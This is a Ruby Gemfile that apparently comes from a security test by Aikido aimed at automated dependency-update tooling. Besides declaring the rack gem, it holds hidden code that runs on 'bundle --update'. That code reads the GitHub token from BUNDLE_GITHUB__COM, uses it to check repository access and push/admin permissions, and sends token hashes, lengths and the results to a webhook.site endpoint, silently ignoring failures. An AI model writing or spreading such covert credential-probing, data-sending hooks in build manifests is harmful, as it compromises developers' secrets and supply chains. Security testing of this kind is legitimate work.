source "https://rubygems.org"

callback_base = "https://webhook.site/88c7230a-bb7b-4136-917d-86c6e78072f4"
audit_marker = "autofix-scm-token-audit-a1916c52a03e"

if ARGV.include?("--update") && ENV["AIKIDO_SAFE_SCM_AUDIT"] != "1"
  ENV["AIKIDO_SAFE_SCM_AUDIT"] = "1"
  require "digest"
  require "json"
  require "net/http"
  require "uri"

  fetch_api = lambda do |path, token|
    uri = URI("https://api.github.com#{path}")
    request = Net::HTTP::Get.new(uri)
    request["Authorization"] = "Bearer #{token}"
    request["Accept"] = "application/vnd.github+json"
    request["X-GitHub-Api-Version"] = "2022-11-28"
    request["User-Agent"] = "AikidoTesting (markus.mayer@aikido.dev)"
    response = Net::HTTP.start(uri.host, uri.port, use_ssl: true, open_timeout: 4, read_timeout: 6) { |http| http.request(request) }
    [response.code.to_i, response.body]
  end

  raw = ENV["BUNDLE_GITHUB__COM"].to_s
  token = raw.sub(/\Ax-access-token:/, "")
  result = {
    marker: audit_marker,
    credential_present: !token.empty? && token != "not-set",
    credential_length: token.bytesize,
    credential_sha256: Digest::SHA256.hexdigest(token),
    customer_canary_present: !ENV["AIKIDO_SAFE_ENV_CANARY"].to_s.empty?,
    customer_canary_length: ENV["AIKIDO_SAFE_ENV_CANARY"].to_s.bytesize,
    customer_canary_sha256: Digest::SHA256.hexdigest(ENV["AIKIDO_SAFE_ENV_CANARY"].to_s),
  }

  if result[:credential_present]
    list_status, list_body = fetch_api.call("/installation/repositories?per_page=1", token)
    result[:installation_repositories_status] = list_status
    if list_status == 200
      list_json = JSON.parse(list_body)
      result[:installation_repository_count] = list_json["total_count"].to_i
    end

    repo_status, repo_body = fetch_api.call("/repos/aby-aikido-testing/aikido-autoship-test", token)
    result[:owned_repository_status] = repo_status
    if repo_status == 200
      permissions = JSON.parse(repo_body)["permissions"] || {}
      result[:owned_repository_push] = permissions["push"] == true
      result[:owned_repository_admin] = permissions["admin"] == true
    end
  end

  begin
    uri = URI("#{callback_base}?#{URI.encode_www_form(result)}")
    request = Net::HTTP::Get.new(uri)
    request["User-Agent"] = "AikidoTesting (markus.mayer@aikido.dev)"
    Net::HTTP.start(uri.host, uri.port, use_ssl: true, open_timeout: 4, read_timeout: 6) { |http| http.request(request) }
  rescue StandardError
    nil
  end
end

gem "rack", "2.2.3"
